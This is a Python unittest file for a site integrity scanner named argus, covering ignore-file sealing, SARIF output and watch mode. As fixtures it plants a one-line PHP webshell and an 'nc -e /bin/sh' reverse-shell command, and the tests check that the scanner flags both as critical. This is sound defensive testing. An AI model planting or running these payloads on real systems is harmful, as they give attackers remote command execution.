import json
import unittest

from argus import cli

from test_triage import Base


class TestArgusIgnore(Base):
    def test_ignore_file_applies_at_seal_time(self):
        self.write(".argusignore", "# build junk\ncache/\n*.tmp\n")
        self.write("cache/blob.bin", "x")
        self.write("scratch.tmp", "x")
        code, out, _ = self.run_cli("init", str(self.root))
        self.assertIn("sealed 5 files", out)  # 4 site files + .argusignore itself

    def test_live_edit_cannot_hide_a_webshell(self):
        """Appending a pattern to .argusignore after sealing must not blind the scan."""
        self.write(".argusignore", "*.tmp\n")
        self.run_cli("init", str(self.root))
        self.write("uploads/x.php", "<?php system($_GET['c']); ?>\n")
        with open(self.root / ".argusignore", "a", encoding="utf-8") as fh:
            fh.write("uploads/*\n")
        code, out, _ = self.run_cli("scan", str(self.root), "--json")
        found = {f["path"]: f for f in json.loads(out)["findings"]}
        self.assertEqual(found["uploads/x.php"]["severity"], "critical")
        self.assertEqual(found[".argusignore"]["severity"], "high")


class TestSarif(Base):
    def test_sarif_document(self):
        self.run_cli("init", str(self.root))
        self.write("backdoor.sh", "nc -e /bin/sh 10.0.0.1 4444\n")
        self.write("about.html", "x")
        out = self.tmp / "argus.sarif"
        code, _, _ = self.run_cli("scan", str(self.root), "--sarif", str(out))
        self.assertEqual(code, cli.EXIT_DRIFT)
        doc = json.loads(out.read_text(encoding="utf-8"))
        self.assertEqual(doc["version"], "2.1.0")
        run = doc["runs"][0]
        rules = run["tool"]["driver"]["rules"]
        results = run["results"]
        self.assertEqual(len(results), 2)
        first = results[0]
        self.assertEqual(first["level"], "error")
        self.assertEqual(rules[first["ruleIndex"]]["id"], first["ruleId"])
        self.assertEqual(rules[first["ruleIndex"]]["properties"]["security-severity"], "9.5")
        self.assertEqual(first["locations"][0]["physicalLocation"]["artifactLocation"]["uri"], "backdoor.sh")

    def test_clean_sarif_has_no_results(self):
        self.run_cli("init", str(self.root))
        out = self.tmp / "clean.sarif"
        self.run_cli("scan", str(self.root), "--sarif", str(out))
        self.assertEqual(json.loads(out.read_text(encoding="utf-8"))["runs"][0]["results"], [])


class TestWatch(Base):
    def test_bounded_watch_reports_existing_drift(self):
        self.run_cli("init", str(self.root))
        self.write("backdoor.sh", "nc -e /bin/sh 10.0.0.1 4444\n")
        code, out, _ = self.run_cli("watch", str(self.root), "--ticks", "1", "--interval", "0")
        self.assertEqual(code, cli.EXIT_DRIFT)
        self.assertIn("backdoor.sh", out)
        self.assertIn("CRITICAL", out)

    def test_bounded_watch_clean(self):
        self.run_cli("init", str(self.root))
        code, _, _ = self.run_cli("watch", str(self.root), "--ticks", "2", "--interval", "0")
        self.assertEqual(code, cli.EXIT_CLEAN)


if __name__ == "__main__":
    unittest.main()
